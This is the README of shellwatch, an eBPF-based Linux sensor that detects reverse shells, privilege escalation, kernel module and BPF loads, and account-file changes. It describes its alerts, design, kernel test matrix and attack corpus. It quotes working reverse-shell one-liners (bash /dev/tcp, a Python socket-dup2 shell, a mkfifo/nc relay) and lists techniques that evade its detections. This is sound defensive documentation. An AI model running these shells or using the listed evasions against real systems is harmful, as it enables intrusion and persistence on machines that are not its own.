# shellwatch

**English** | [Español](README.es.md)

A runtime security sensor for Linux built on eBPF. Small programs in the kernel capture what processes do; a static Go binary decides what it means.

The goal is to detect reverse shells and privilege escalation by checking invariants of kernel state at the points an attacker cannot avoid (exec, fork, a change of credentials, the mapping of code), instead of matching sequences of system calls that have a dozen equivalent spellings.

> **Status: early (v0.9).** The pipeline works end to end: the life of every process, from its creation to its exit, is captured in the kernel, delivered in order, recorded and replayed, every execution is placed in its lineage and its container, and the kernel side is tested on six kernel series. Eleven detections raise alerts: two find a shell that is connected to the network, five find the ways to root that the rules of the system do not give, one finds a program that runs from a file with no name, two find code that is put into the running kernel, a module or a BPF program, and one finds a change to the files that say who may log in and who may become root. They are measured against [an attack corpus, a set of escalations, a set of loads, a set of edits and a benign suite](#what-it-was-tried-against), with [what gets past them](docs/evasion.md) written down. It installs from a package, runs as a service without privileges, and writes its alerts in the Elastic Common Schema. It is [compared with other sensors](docs/comparison.md). It detects the public exploits of [two real vulnerabilities](docs/cve.md). What comes next is days of ordinary use, see [where it is going](#where-it-is-going). Nothing here should be relied on to protect a machine yet.

![On the left an attacker gets a shell through a web service. On the right shellwatch raises a critical alert at that moment, with where the shell came from.](docs/images/demo.svg)

*A web service with a command injection, attacked in a virtual machine. The text and the times are [those of the recording](test/demo/recording.json); `make demo` makes another.*

## Try it

Building needs only Go. The kernel object is committed, so no C compiler is involved.

The repository carries a recording made in a virtual machine while two shells connected back to a listener, the classic `bash -i >& /dev/tcp/...` and a Python script that puts a socket on its own descriptors and starts `/bin/sh`. Replaying it needs no privileges and gives the alerts the live sensor gave:

```console
$ make build
$ bin/shellwatch replay test/replays/direct-shell.jsonl
10:10:24.114277 alert incident=1 change=opened severity=critical rule=R1 name=direct-shell pid=74 ppid=73 uid=0 euid=0 comm="bash" file="/usr/bin/bash" args=["bash" "-i"] stdio=[tcp:127.0.0.1:50374->127.0.0.1:4444 tcp:127.0.0.1:50374->127.0.0.1:4444 tcp:127.0.0.1:50374->127.0.0.1:4444] peer=127.0.0.1:4444 lineage=["init" "shell.sh" "bash" "bash"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444" "the program is named like a shell or a script interpreter: bash"]
10:10:24.552920 alert incident=2 change=opened severity=critical rule=R1 name=direct-shell pid=79 ppid=78 uid=0 euid=0 comm="python3" file="/usr/bin/python3" args=["/usr/bin/python3" "-c" "import os, socket, subprocess\ns = socket.socket()\ns.connect((\"127.0.0.1\", 4444))\nfor fd in (0, 1, 2):\n    os.dup2(s.fileno(), fd)\nsubprocess.call([\"/bin/sh\", \"-i\"])"] stdio=[tcp:127.0.0.1:50386->127.0.0.1:4444 tcp:127.0.0.1:50386->127.0.0.1:4444 tcp:127.0.0.1:50386->127.0.0.1:4444] peer=127.0.0.1:4444 lineage=["init" "shell.sh" "python3" "python3"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444" "the program is named like a shell or a script interpreter: python3"]
```

An alert is one line. `incident` numbers the intrusion it belongs to and `change` says whether this line opens it or makes it worse. Each of those shells went on to run commands, and every one of them inherited the connection: they are counted in the incident, not printed as alerts of their own. `severity` follows what the connection can be used for: input and output on the network is `high`, and a program named like a shell is one step above. `why` says what was seen, in words. The second alert is raised when the Python process creates a child, before any shell is executed: what is checked is what the descriptors are, not which calls put them there or what the program is called. [ADR 0007](docs/adr/0007-direct-shell-is-a-state-of-the-standard-descriptors.md), [ADR 0008](docs/adr/0008-one-alert-per-incident.md)

A second recording was made while a shell read a named pipe and `nc` carried what it read and what it wrote, the one-liner `cat f | sh -i 2>&1 | nc host port > f`. That shell has no socket at all:

```console
$ bin/shellwatch replay test/replays/relayed-shell.jsonl
13:21:43.875392 alert incident=1 change=opened severity=high rule=R2 name=relayed-shell pid=81 ppid=77 uid=0 euid=0 comm="sh" file="/usr/bin/sh" image="bash" args=["sh" "-i"] stdio=[pipe pipe pipe] peer=127.0.0.1:4444 relays=[pid=82 comm="nc" exe="/usr/bin/nc" for=input,output input_via=80 holds=tcp:127.0.0.1:39454->127.0.0.1:4444] lineage=["init" "session.sh" "relay.sh" "sh"] why=["standard input is a pipe and standard output is a pipe" "one process holds the other end of both, and a TCP socket connected to 127.0.0.1 port 4444" "the program is named like a shell or a script interpreter and was started to read what it runs from standard input: bash"]
```

Its three descriptors are pipes. `image` is the name of the file that runs, shown when the path does not end in it: on the machine of the recording `/usr/bin/sh` is a link to bash. `relays` names the process both of them lead to: `nc`, which holds the connection, reads what the shell prints and feeds it through the `cat` that is pid 80. The sensor learned that by asking the kernel who held the two pipes. The first time it asked, when the shell started, `nc` had not connected yet; it asked again 300 ms later, and that is the time of the alert. The answers of the kernel are events of the recording, `-show holdings` prints them, and so a replay reaches the same alert with no kernel to ask. [ADR 0010](docs/adr/0010-the-other-end-of-a-file-is-asked-for.md), [ADR 0011](docs/adr/0011-a-relayed-shell-is-a-shell-whose-two-sides-lead-to-a-connection.md)

Some programs are in one of those states by design: a service that inetd or systemd starts on the accepted connection has it as its standard input, and the shell of a login over ssh is driven by sshd from a connection. An exception tells the sensor so. It names the program by the identity of its executable, device and inode, and by where it runs, never by its name, and it must give a reason. [docs/exceptions.md](docs/exceptions.md)

```console
$ sudo bin/shellwatch run -exceptions /etc/shellwatch/exceptions.yaml
```

The sensor can also refuse that first shell instead of only reporting it. `-block` is off unless asked for and needs the BPF security module, which `doctor` looks for. Here `bash -i >& /dev/tcp/127.0.0.1/4444 0>&1` was typed in a virtual machine with kernel 6.12:

```console
$ sudo bin/shellwatch run -block
17:57:22.815295 alert incident=1 change=opened severity=critical rule=R1 name=direct-shell pid=97 ppid=96 uid=0 euid=0 comm="bash" file="/usr/bin/bash" args=["bash" "-c" "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"] stdio=[tcp:127.0.0.1:43548->127.0.0.1:4444 tcp:127.0.0.1:43548->127.0.0.1:4444 tcp:127.0.0.1:43548->127.0.0.1:4444] peer=127.0.0.1:4444 refused="/usr/bin/bash" because=file lineage=["init" "sh" "bash" "bash"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444" "the program it asked to run is named like a shell or a script interpreter: bash" "the execution was refused"]
```

The process of the alert is the one that asked, and `refused` is the file it was not let run. The interactive bash never started: the caller got "Operation not permitted" and went on. Nothing is killed, and nothing is refused that the alert would not have called critical. [docs/detections/R1-direct-shell.md](docs/detections/R1-direct-shell.md#refusing-the-shell)

For the tools that collect logs, `-output ecs` writes each alert as a line of JSON with the field names of the Elastic Common Schema: the process and its parent, the file, both ends of the connection, the rule and the technique of MITRE ATT&CK. `-output ocsf` writes the same as a Detection Finding of the Open Cybersecurity Schema Framework, and the tests check what it writes against the schema. [docs/alerts.md](docs/alerts.md)

Live, the sensor is quiet until something is wrong. `-show` adds the events it is working from:

```console
$ sudo bin/shellwatch run -show exec
09:48:01.912648 exec pid=74 ppid=73 uid=0 euid=0 comm="sh" file="/bin/sh" args=["sh" "-c" "ls / >/dev/null; uname -r"] stdio=[pts/0 pts/0 pts/0] lineage=["init" "demo.sh" "script" "sh"]
09:48:01.919406 exec pid=75 ppid=74 uid=0 euid=0 comm="ls" file="/usr/bin/ls" args=["ls" "/"] stdio=[pts/0 null pts/0] lineage=["init" "demo.sh" "script" "sh" "ls"]
09:48:01.924471 exec pid=74 ppid=73 uid=0 euid=0 comm="uname" file="/usr/bin/uname" args=["uname" "-r"] stdio=[pts/0 pts/0 pts/0] lineage=["init" "demo.sh" "script" "uname"]
```

`lineage` is where the process came from, the oldest ancestor first. It reaches back through processes that were already running when the sensor started, and through ancestors that have since exited. A process in a container also gets `container=` with the short id of the container, and on a node of Kubernetes the namespace, the pod and the name that the pod gives the container. A chain with a missing ancestor starts with `...` instead of looking complete.

`stdio` is what descriptors 0, 1 and 2 of the process were at that instant: a terminal (`pts/0`), `null`, a `file`, a `pipe`, a local socket (`unix`), a network connection with its two ends (`tcp:LOCAL->REMOTE`), or `-` for one that is closed. The names are made from numbers the kernel reported about the open file (its type, its device, its filesystem, the family and the addresses of a socket), never from a path or from what the program is called.

Every string that comes from the monitored system is quoted and escaped before it reaches the terminal: a file name, an argument or the name of an ancestor cannot repaint the screen or forge a line.

The sensor reports the whole life of a process. Here a shell creates a process that executes a program with a TCP connection as its standard input, output and error, which then executes another. The alert comes right after the event that explains it, and the second execution joins the incident without a line of its own:

```console
$ sudo bin/shellwatch run -show fork,exec,exit
09:48:01.949489 fork pid=78 ppid=77 uid=0 euid=0 comm="bash" stdio=[pts/0 pts/0 pts/0]
09:48:01.950733 exec pid=78 ppid=77 uid=0 euid=0 comm="env" file="/usr/bin/env" args=["env" "true"] stdio=[tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444] lineage=["init" "demo.sh" "script" "bash" "env"]
09:48:01.950733 alert incident=1 change=opened severity=high rule=R1 name=direct-shell pid=78 ppid=77 uid=0 euid=0 comm="env" file="/usr/bin/env" args=["env" "true"] stdio=[tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444] peer=127.0.0.1:4444 lineage=["init" "demo.sh" "script" "bash" "env"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444"]
09:48:01.952874 exec pid=78 ppid=77 uid=0 euid=0 comm="true" file="/usr/bin/true" args=["true"] stdio=[tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444] lineage=["init" "demo.sh" "script" "bash" "true"]
09:48:01.953782 exit pid=78 status=0
```

| Event | When | What it carries |
| --- | --- | --- |
| `exec` | A process replaces its image | Who it is and who created it, its real and effective uid, the file that runs (device and inode, owner and mode, and the name it has in its directory), the path given to `execve`, the arguments, its control group, its mount and pid namespaces, and what its descriptors 0, 1 and 2 are: the kind of file and its identity and, for a socket, its family, protocol, state and both ends |
| `fork` | A process is created. Threads are not processes and are not reported | The same facts about the new process, except the path and the arguments |
| `exit` | The last thread of a process ends | Its exit status, or the signal that killed it |
| `snapshot` | Once for every process that was already running when the sensor started | The same facts as `fork`, plus the path of its image and its arguments |
| `holdings` | The sensor asked the kernel who holds a file, or what a process holds, and this is the answer | The open files that were asked about: the process, the descriptor number, what the file is, and the identity of its other end when it is a local socket or the master of a pseudo-terminal |
| `creds` | A process is about to get credentials that hold more than the ones it had: a user id that becomes 0, a capability it was not permitted, a user namespace less deep than its own. Also when it is found with others than the last ones it was given | The same facts as `fork`, both sets of credentials (user and group ids, capabilities, user namespace), and, when the execution of a program gives them, the file they come from, with its path and who controls it and its directory |
| `code` | A process that has privileges because a program gave them to it is about to run code from a file that is not of root, or that somebody else can write. Once for each process and file | The same facts as `fork`, the file with its owner, its group, its mode and its path, and the program that gave the privileges |
| `helpers` | Once, when the sensor starts | The paths of the programs that the kernel is set up to start by itself, such as `modprobe` and the one that takes crashes |
| `cgroup`, `cgroup_gone` | A control group is created or removed, and once for every group that already existed | Its id and its path, which is what ties a process to its container |
| `refused` | Only with `run -block`: the kernel did not let a process execute a file, because it would have been a shell whose standard input and output are a connection | The same facts as `fork` about the process that asked, the file it asked for (device and inode, owner, group, mode and size, and the name it has in its directory), the path it gave, and which of the two reasons it was |
| `pod` | On a node of Kubernetes, before the first event of a process in a pod, and again when the name of its container is known | The control group, the uid of the pod, and what the sensor read from the files of the node: its namespace, its name and the name of the container |
| `loss` | The kernel had to drop records because the ring buffer was full | How many, by kind of event |

The hooks are attached before the snapshot is taken, so a process born in between is seen twice instead of not at all.

Record what the kernel reports and replay it later, on any machine, without privileges:

```console
$ sudo bin/shellwatch record -o events.jsonl
$ bin/shellwatch replay events.jsonl
$ bin/shellwatch replay -output jsonl events.jsonl
```

A recording is JSON Lines with a format version, written in printable ASCII only, so a hostile file name cannot smuggle a terminal escape or a text-reordering character into it. The reader accepts a line only in the exact form the writer produces, which leaves no room for two tools to read the same line differently. `record` never writes through a path that already exists. Replaying goes through the same code as live events, which is what lets the logic above the kernel be tested in CI with neither a kernel nor root. When the kernel had to drop events because the ring buffer was full, `run` and `record` say so and a `loss` event marks the place in the stream: output with holes must not look complete.

To leave it running, install the Debian or the RPM package of a release: it has a [service for systemd](docs/service.md), and its files are signed and [can be verified](docs/service.md). `shellwatch baseline` proposes the [exceptions](docs/exceptions.md#starting-from-a-recording) of the machine from a recording, for you to review, and there is an [example dashboard](examples/dashboard/README.md) for the alerts.

The service never runs as root. It starts with four capabilities and gives them up once it is watching, so what reads the names and arguments of an attacker is a process with no privileges, no network and no file to write to. [ADR 0019](docs/adr/0019-the-sensor-gives-up-its-privileges-once-it-watches.md)

On Kubernetes it runs as a [DaemonSet](docs/kubernetes.md), from an image that holds the program and nothing else, and an alert says the namespace, the pod and the container. The pod is not privileged. It has no token for the API server and no socket of the container runtime: the names come from files of the node. It starts as root with five capabilities, because Kubernetes gives them to nobody else, and becomes a user of its own with none once it is watching. [ADR 0025](docs/adr/0025-a-pod-is-named-from-the-files-of-its-node.md)

Requirements to run: Linux on x86-64 with kernel 5.15 or newer, or on arm64 with kernel 6.4 or newer, with BTF (`/sys/kernel/btf/vmlinux` exists), and `CAP_BPF` plus `CAP_PERFMON`, or root. `doctor` checks them, and with privileges it also loads the programs, without attaching them, to prove that this kernel's verifier accepts them:

```console
$ sudo bin/shellwatch doctor
[ok]   Architecture              x86-64
[ok]   Kernel release            "6.12.123" is 5.15 or newer
[ok]   Kernel BTF                /sys/kernel/btf/vmlinux exists
[ok]   Capabilities              CAP_SYS_ADMIN is effective
...
[ok]   Sensor programs           the kernel verifier accepts them
[ok]   Blocking                  possible: the BPF security module is active and the kernel accepts the programs that refuse an execution

The sensor can run here.
```

It exits with status 1 and names the failed check when the sensor cannot run, so a deployment can refuse to start blind instead of finding out later.

## How it is built

- **Facts in the kernel, decisions in user space.** The eBPF programs read kernel state at the instant something happens, where there is no window for the process to change it, and send it up. What is legitimate, what is an exception and how things correlate is decided in Go, where it can be tested and changed without fighting the verifier. [ADR 0003](docs/adr/0003-kernel-user-boundary.md)
- **Invariants at chokepoints, not syscall sequences.** No program hooks a system-call tracepoint. Those do not see 32-bit system calls on x86-64 or operations made through io_uring, and every sequence has equivalents. [ADR 0002](docs/adr/0002-invariants-not-sequences.md)
- **Identities that cannot be reused or renamed.** A process is its pid plus its start time: the kernel reuses pids, and the pair is unique while the machine is up. A file is its device plus its inode: what runs is identified by what the kernel opened, not by a path that can point somewhere else a moment later.
- **A process table built from the events alone.** Lineage and container come from a table that never looks at the machine: it is fed the same events that get recorded, so a recording replays to the same answers. It holds a bounded number of processes, remembers one that exited only while something that is still held descends from it, and expects holes: when a pid comes back with another start time, the exit that was missed is inferred.
- **Detections that read state, not names.** The first one asks what descriptors 0, 1 and 2 are. An internet socket that is not listening is a signal under any program name; the name only makes it more urgent. [ADR 0007](docs/adr/0007-direct-shell-is-a-state-of-the-standard-descriptors.md)
- **The other end is asked for, not followed.** The second detection needs to know who holds the other end of a pipe or a terminal. No hook follows `pipe`, `dup` or `socketpair`: when there is a question, a BPF iterator walks the tables of open files once, and the answer travels as an event, so it is recorded and a replay asks nothing. [ADR 0010](docs/adr/0010-the-other-end-of-a-file-is-asked-for.md), [ADR 0011](docs/adr/0011-a-relayed-shell-is-a-shell-whose-two-sides-lead-to-a-connection.md)
- **A privilege is judged by the credentials it came from.** The third detection has no list of programs that may become root. It reads the old and the new credentials in the function where the kernel installs them, and applies the kernel's own rules to the pair: `sudo` passes because its transition is allowed, not because of its name. The fourth remembers what was installed, and finds what was written over it. The other three ask who controls the code that runs as root: what a set-user-ID program loads, that program itself, and what the kernel starts by itself. [ADR 0012](docs/adr/0012-a-privilege-is-judged-by-the-credentials-it-came-from.md), [ADR 0013](docs/adr/0013-credentials-are-compared-with-the-last-ones-installed.md), [ADR 0015](docs/adr/0015-code-with-given-privileges-must-be-of-root.md), [ADR 0016](docs/adr/0016-a-program-that-gives-root-must-be-under-the-control-of-root.md), [ADR 0017](docs/adr/0017-the-kernel-may-only-start-what-it-was-set-up-to.md)
- **Exceptions by identity.** What is legitimate is named by the device and inode of its executable, which must belong to root, together with what it descends from or the control group it runs in. A name, a path, a link or a mount over the path neither makes nor defeats an exception. The file is read strictly and its hash is printed at startup. [ADR 0009](docs/adr/0009-exceptions-by-file-identity.md)
- **One alert per incident.** What a suspect process starts belongs to the same incident. An alert is raised when an incident opens and again only when it gets worse, with no clock involved, so a recording replays to the same alerts. A routine that repeats the same alert is [counted after the third](docs/alerts.md#the-same-alert-again), unless it is urgent. [ADR 0008](docs/adr/0008-one-alert-per-incident.md)
- **One ordered ring.** Events travel through a BPF ring buffer shared by all CPUs, which keeps a single global order, and losses are counted per kind of event.
- **A reproducible kernel object.** The object embedded in the binary is built by a pinned compiler from pinned headers, and CI rebuilds it and fails on any difference. [ADR 0005](docs/adr/0005-reproducible-kernel-object.md), [ADR 0006](docs/adr/0006-kernel-types-from-the-test-matrix.md)

All decisions are in [docs/adr](docs/adr/README.md).

## Tested kernels

The kernel programs are loaded and exercised inside virtual machines, on every pull request, on these kernels:

| Series | Version tested on 2026-12-23 |
| --- | --- |
| 5.15 | 5.15.221 |
| 6.1 | 6.1.196 |
| 6.6 | 6.6.166 |
| 6.12 | 6.12.123 |
| 6.18 | 6.18.70 |
| 7.3 | 7.3.10 |

They are the upstream stable kernels published by [cilium/ci-kernels](https://github.com/cilium/ci-kernels), plus the kernel of the CI runner itself. Only what this matrix tests is claimed as supported; distribution kernels with their own patches are not in it yet. [ADR 0001](docs/adr/0001-supported-kernels.md)

### arm64

On arm64 the sensor needs Linux 6.4 or newer, built with `CONFIG_DYNAMIC_FTRACE_WITH_DIRECT_CALLS`: older kernels of arm64 cannot attach a program to a kernel function, which 31 of its 49 programs are. Below that `doctor` and `run` say so and load nothing. The kernel programs are the same sources, compiled a second time against the types of an arm64 kernel. [ADR 0029](docs/adr/0029-arm64-from-the-first-kernel-that-attaches-to-a-function.md)

The virtual machines of the matrix above are of x86-64. GitHub's arm64 runners have no KVM, so on arm64 every pull request tests the kernel of the runner, and two older kernels emulated on an x86-64 runner with a part of the tests. This is what was measured before the first of those jobs ran, on 2026-12-27, on an x86-64 machine that emulated the kernel with QEMU and no KVM:

| What | Where | Result |
| --- | --- | --- |
| The sensor refuses to start, and the kernel refuses the attachment by itself | arm64 6.1, emulated | 1 test, passed, in 12 s |
| The tests of what is captured, of the descriptors of a process and of a relayed shell | arm64 6.6, emulated | 31 of 31 passed, in about 5 minutes |
| The tests of containers on an overlay, of the helpers of the kernel, of a sensor without its privileges and of the two copies of a hook | arm64 6.6, emulated | 7 passed, 2 failed |
| The whole of the kernel tests | arm64 6.12, emulated | 85 passed, 10 did not run for lack of what they need, 12 failed, and the run was cut at 24 minutes with some 45 tests not started |
| The same tests after the change, on x86-64 | x86-64 6.12, with KVM | 156 passed, 3 did not run |

The 12 that failed, and one of the two on 6.6, failed for one reason that is not arm64: the files of an emulated guest belong to the user who started it and not to root, and the tests of exceptions and of set-user-ID programs take that, rightly, for a system that somebody else controls. The other one on 6.6, a test of many processes at once, ran out of time under emulation. None of them is among the tests that the emulated jobs run.

Built for arm64 and not run anywhere yet: the program of a release, its archive, its Debian and RPM packages and its container image. Not built for arm64 at all: the kernel module of the lab, so the escalations and the tests that load a module were never run there. Not tried: the attack corpus, the service under systemd, Kubernetes and the comparison with other tools, of which the first two have a job on the arm64 runner.

## What it was tried against

The detections are run against an [attack corpus](docs/corpus.md): 58 ways of getting a shell over the network, one per script, taken from revshells.com, GTFOBins and the known ways around a sensor like this one. The lab plays the other end of each shell and asks it a question, so a technique that does not really work fails the run instead of counting as detected.

| | Techniques | What the sensor says |
| --- | --- | --- |
| A shell or an interpreter with the connection on its descriptors: bash, zsh, python, perl, ruby, node, php, socat, busybox, compiled C; reverse and bind; TCP, UDP, IPv6 and MPTCP | 32 | alert, by the first detection |
| The same, made hard to see: renamed, reached through a link of another name, run from memory, run from a file that was removed, run through `ld.so`, executed again as `/proc/self/exe`, a forged name, 32-bit system calls, a descriptor passed from another process, a listening socket connected later | 10 | alert, by the first detection |
| A relayed shell: pipes, a pseudo-terminal or a local socket, with another process carrying the bytes: `mkfifo` with `nc` or `telnet`, `ncat -e`, `socat`, node, a pseudo-terminal from Python, a shell reached through a link of another name or copied under one; TCP and UDP | 10 | alert, by the second detection |
| A relayed shell written to get past the second detection: a shell given a loop with `-c`, two relays in a row | 2 | **nothing**, each a known limit |
| An implant that uses no shell | 2 | **nothing**, out of scope |
| An implant that uses no shell, run from a file in memory that has no name | 1 | alert, by the eighth detection |
| A shell that is only ever given built-in commands | 1 | **nothing** until its first program |

Every one of the 58 gives the expected verdict on each kernel of the matrix; `make lab` runs them, and so does [a workflow](.github/workflows/lab.yml), in virtual machines, on the runner and with the attacks inside a container. What gets past the sensor, and why, is in [docs/evasion.md](docs/evasion.md).

Privileges are tried apart, in [sixteen escalations](docs/escalations.md), each by an ordinary user that has to end up reading a file of root. The last step of an exploit of the kernel, which is to have it hand out the credentials of root, is done by a small kernel module. A set-user-ID program with a bug on purpose stands for the ones that real programs had. All of it is installed only in the virtual machines of the lab:

| | Escalations | What the sensor says |
| --- | --- | --- |
| The kernel installs new credentials: all of those of init, only the effective id, only the capabilities, and from inside a user namespace | 4 | alert, `critical`, by the third detection |
| Nothing is installed: the ids are written over in the credentials in use, or the process is made to point to those of root, in full or only for what it acts as | 4 | alert, `critical`, by the fourth detection |
| A set-user-ID program loads a library, or executes a program or a script, that its user wrote | 3 | alert, `critical`, by the fifth detection |
| A program that gives root is in a directory of the user, or belongs to the user | 2 | alert, `high` and `critical`, by the sixth detection |
| The path of a program that the kernel starts by itself is written over: that of `modprobe`, and the one that takes crashes | 2 | alert, `critical`, by the seventh detection |
| A set-user-ID program starts a shell, and the shell reads the script of the user by itself | 1 | nothing: the only program that runs is one of root |

Code that is put into the kernel is tried in [fourteen loads](docs/loads.md), each by root: a module, or a BPF program of two instructions. What a system does by itself is among them, and so is what the sensor is expected to miss. The module does nothing, and is loaded only in the virtual machines of the lab:

| | Loads | What the sensor says |
| --- | --- | --- |
| A module from a temporary directory, from a file in memory, from a file that was removed, or from a copy of the tree of modules under a directory of everybody | 4 | alert, `high`, by the ninth detection |
| A module that an interpreter hands to the kernel from its own memory | 1 | alert, `medium`, by the ninth detection |
| A module that was not built with the kernel, in a file of root where the modules of the kernel are kept, as DKMS leaves one | 1 | alert, `low`, by the ninth detection |
| A BPF program for the functions of the kernel or for a network device, loaded with the bare system call | 2 | alert, `medium`, by the tenth detection |
| The same, by a loader that is a file of an ordinary user | 1 | alert, `high`, by the tenth detection |
| What a system does: a module that says it is the kernel's own, loaded from where they are kept, a BPF program for the devices of a control group, and one that filters a socket | 3 | nothing, as it should |
| A classic filter on a socket that receives every packet, as BPFDoor uses, and a BPF program of the type for one socket given to such a socket | 2 | **nothing**, each a known limit |

Changes to the files of the accounts are tried in [thirty edits](docs/accounts.md), each by root, in a tree of directories that stands for the machine: no account of a real machine is changed. The tools of a system are among them, run for real, and so is what the sensor is expected to miss:

| | Edits | What the sensor says |
| --- | --- | --- |
| An account with user id 0, an empty password or a new member of a group, written into the file where it is, or with `sed -i`, a rename, a second name, a mapping or `/proc/self/root`; a rule added to a file of sudo; `doas.conf` made a symbolic link | 14 | alert, `medium`, by the eleventh detection |
| A new file with a rule in `sudoers.d`, written there or moved in, and `visudo` | 3 | alert, `low`, by the eleventh detection |
| The same account, added from a shell on a connection | 1 | alert, in the incident of the shell, by the first and the eleventh detection |
| What a system does: `useradd` and `userdel`, `groupadd` and `gpasswd`, `usermod`, `chpasswd`, `chage`, a system user of a package with `useradd -r` and with `systemd-sysusers`, `vipw`, and a user who changes their own password with `passwd` | 9 | nothing, as it should |
| A second root added with `useradd -o -u 0`, a key for root in `authorized_keys`, and a line in `/etc/pam.d` | 3 | **nothing**, each a known limit |

The other side is measured too. A [benign suite](docs/benign.md) of 24 scenarios of ordinary work runs next to the sensor: a login over ssh, commands over ssh with and without a terminal, scp, rsync, git and ansible over ssh, `curl | sh`, a clone and a build as a CI job does them, `make -j`, `npm install`, tmux, set-user-ID programs and user namespaces, services made with socat and rsync, building and entering containers with Docker, a program that is built in a temporary directory and run from there, a daemon that runs itself again after an upgrade, and a program that runs a copy of itself from memory as a container runtime does. Nothing is raised about any of them once sshd, a service started the way inetd starts one, a health check that bash makes by itself and the program that copies itself have their exceptions: sshd hands every connection to a program as its standard input and drives the shell of a login from that connection, which are exactly the two shapes the detections look for.

## Where it is going

| Detection | What is checked | State |
| --- | --- | --- |
| Direct shell | At every exec and fork, and for what was already running: is standard input, output or error a network socket, whatever the binary is called | **detects** (R1) |
| Relayed shell | For a shell or an interpreter started to read commands from a pipe, FIFO, socket pair or pty: who holds the other end of what it reads and of what it writes, and does that process hold a network connection | **detects** (R2) |
| Root without a legitimate path | When a process gets new credentials: a user id that becomes 0, a capability that was not permitted, or a user namespace left for a less deep one, when neither the old credentials nor the exec of a setuid binary of root allowed it | **detects** (P1) |
| Credential integrity | When a process creates another, gets new credentials or ends: does it have the last credentials that the kernel installed on it, or did somebody write over them | **detects** (P2) |
| Foreign code with given privileges | For every file that a process runs code from while it has privileges that a setuid program, or one with capabilities, gave it: does the file belong to somebody other than root, or can somebody else write it | **detects** (P3) |
| Untrusted program | When the execution of a program makes a process root, or gives it a capability that leads there: does the program, or its directory, belong to somebody other than root, or can anybody write there | **detects** (P4) |
| Unexpected helper | For every program that the kernel starts by itself: is it one that it was set up to start, and does only root control the file | **detects** (P5) |
| Nameless program | At every exec: does the file that runs have a name in some directory, or is it only in memory, removed, or never given one | **detects** (X1) |
| Foreign module | When the kernel takes a module: does it hold anything against it, and did it read it from a file of root that is kept with the modules of the running kernel | **detects** (K1) |
| Kernel program | When the kernel takes a BPF program: is its type one that sees only a socket or a control group, or one that sees the whole machine | **detects** (K2) |
| Account change | When a file that says who may log in or who may become root changes: was it root, with a program of root, by giving the name to a new file, and under the lock of the accounts | **detects** (A1) |

The sensor reports, and one thing it can also stop. With `run -block` the kernel refuses the execution that the first detection calls critical, a shell whose standard input and output are a connection, before the shell runs. It is off unless asked for, it needs the BPF security module, and it refuses nothing that the detection would not have called critical. That includes the few harmless things that the detection calls critical, such as a script read by dash that gives one program a connection. What it stops and what it does not is measured in [the evasion matrix](docs/evasion.md#refusing-the-shell); the reasons are in [ADR 0023](docs/adr/0023-a-shell-on-a-connection-can-be-refused-before-it-runs.md).

Each detection has [a sheet](docs/detections/README.md) with what it looks at, what it misses, how to test it and what to do about an alert. Alongside them: a [threat model](docs/threat-model.md); the [evasion matrix](docs/evasion.md), which grows with each of them; a [comparison with Falco, Tetragon and Tracee](docs/comparison.md) on the same set of attacks; the public exploits of [two real vulnerabilities](docs/cve.md), in `sudo` and in glibc, both detected on the six kernels; and [what it costs](docs/performance.md): about 50 µs for each program that starts, and around 1 % more time to compile C.

## Limitations today

- A service that is handed a connection as its standard descriptors by design, as inetd does, raises an alert until an [exception](docs/exceptions.md) is written for it, and so does a program that drives a shell from a connection by design. sshd is both, and needs three; [the example file](examples/exceptions.yaml) has them.
- An exception takes the identity of a program when the sensor starts. After an upgrade replaces the program the sensor has to be restarted. A program inside a container is named by [the file of its image layer](docs/exceptions.md#programs-inside-containers), and a new version of the image needs a new entry.
- A relayed shell is looked for among the programs that have the name or the size of a shell or an interpreter and were started to read commands from standard input. A copy of the shell under another name with a byte added, a shell given a loop with `-c`, and two relays in a row joined by a local socket get past it; two techniques of the corpus measure the last two. [docs/evasion.md](docs/evasion.md#the-relayed-shell)
- A relayed shell is found when the kernel answers who holds its other end, not at the instant it starts: a few milliseconds later when the relay is already connected, up to a minute and a half later when the relay connects long after and the shell creates no process. One that is gone by then is not found.
- Asking the kernel is a walk of every open file of the machine: 28 ms on one with 100,000 files open, as measured in a virtual machine. The sensor asks at most five times a second, and about thirteen times a minute when no shell is starting.
- What the kernel is set up to start by itself is read when the sensor starts. After a change of `core_pattern`, as the installation of a crash handler makes, the sensor has to be started again. [docs/evasion.md](docs/evasion.md#the-unexpected-helper)
- An exploit that changes a program of root in the page cache is not seen: every change of credentials there is one the kernel allows. One that writes over its own credentials in kernel memory is seen when it creates a process, runs a program or ends, not at the instant it does it. [docs/evasion.md](docs/evasion.md#the-unearned-privilege)
- A program is reported for having no name, not for where it is. One in `/tmp` or `/dev/shm` that has a name raises nothing, and neither does a script that an interpreter reads from memory, the dynamic loader told to load a file from memory, or a file that is removed once its program runs. A program that runs a copy of itself from memory, as runc does without root, raises a `low` alert until an exception names it. [docs/evasion.md](docs/evasion.md#the-nameless-program)
- Code in the kernel is reported when it is loaded, and by what the kernel says about it. On a kernel that verifies no signatures, a module that says it was built with the kernel, in a file of root where the modules are kept, raises nothing. A classic socket filter, as BPFDoor uses, is not a load and is not seen, and where a BPF program is attached is not looked at. Every tool that traces the kernel raises a `medium` alert until an exception names it. What was loaded before the sensor started is not reported. [docs/evasion.md](docs/evasion.md#code-in-the-kernel)
- A change to the files of the accounts is judged by who made it and how, and the file is never read. Root at a terminal who adds a second root with `useradd` raises nothing, and a rule moved into `sudoers.d` is only `low`, as `visudo` is. The `authorized_keys` of root, `/etc/pam.d` and the rules of polkit are not looked at. A tool that writes `/etc/passwd` itself and takes no lock raises a `medium` alert until an exception names it. An `/etc` that is a mount of its own is not recognised. [docs/evasion.md](docs/evasion.md#the-files-of-the-accounts)
- Foreign code is seen when it is in a file: a library, a program or a script that is executed. Machine code injected into a process, and a script that an interpreter opens by itself, are not seen. [docs/evasion.md](docs/evasion.md#the-foreign-code)
